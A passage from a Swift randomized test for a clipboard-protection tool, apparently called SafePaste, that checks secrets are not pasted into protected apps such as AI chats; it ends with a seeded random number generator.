                    && !clip.items.contains { $0.has("org.nspasteboard.ConcealedType") }
                copiedAt = scene.clock.time
                if Bool.random(using: &random) { scene.goTo(front) }
            case 3:
                guard front.isAIChat, let sent = lastSent, let text = sent.sent.items.first?.text,
                    let back = sent.original.items.first?.text, sent.sent.items.count == 1
                else { continue }
                scene.test.copy("Sure:\n" + text)
                expected = SafePasteClip(text: "Sure:\n" + back)
                isAnswer = true
                copiedAt = scene.clock.time
            case 4:
                scene.clock.advance(Double.random(in: 0..<1.5, using: &random))
                scene.goTo(front)
            case 5:
                let wait = scene.clipboard.makeException(for: front).readyIn ?? 0
                scene.clock.advance(wait + 1.01)
                scene.goTo(front)
            default:
                let isExpired = scene.clock.time - copiedAt > 40
                scene.paste(into: front)
                let protects = isAnswer ? front.protectsAnswers : front.protectsClips
                if protects {
                    for secret in secrets {
                        #expect(
                            !scene.test.holds(secret), "seed \(seed), step \(step), \(front.kind)")
                    }
                    if front.isAIChat, !isAnswer { lastSent = (scene.test.contents, expected) }
                } else if !isExpired {
                    let found = scene.test.contents.items.map(\.text)
                    #expect(
                        found == expected.items.map(\.text)
                            || found.isEmpty && expected.items.allSatisfy { $0.text == nil },
                        "seed \(seed), step \(step), \(front.kind)")
                    if !isAnswer {
                        #expect(scene.test.userContents == expected, "seed \(seed), step \(step)")
                    }
                }
            }
            if front.protectsClips, !isAnswer {
                // Also a paste with the mouse, after the next look at the pasteboard.
                scene.goTo(front)
                for secret in secrets {
                    #expect(!scene.test.holds(secret), "seed \(seed), step \(step), menu")
                }
            }
        }
    }
}

struct SafePasteGenerator: RandomNumberGenerator {
    private var state: UInt64
    init(seed: UInt64) { state = seed &* 0x9E37_79B9_7F4A_7C15 &+ 0x1234_5678_9ABC_DEF1 }
    mutating func next() -> UInt64 {
        state &+= 0x9E37_79B9_7F4A_7C15
        var z = state
        z = (z ^ (z >> 30)) &* 0xBF58_476D_1CE4_E5B9
        z = (z ^ (z >> 27)) &* 0x94D0_49BB_1331_11EB
        return z ^ (z >> 31)
    }
}
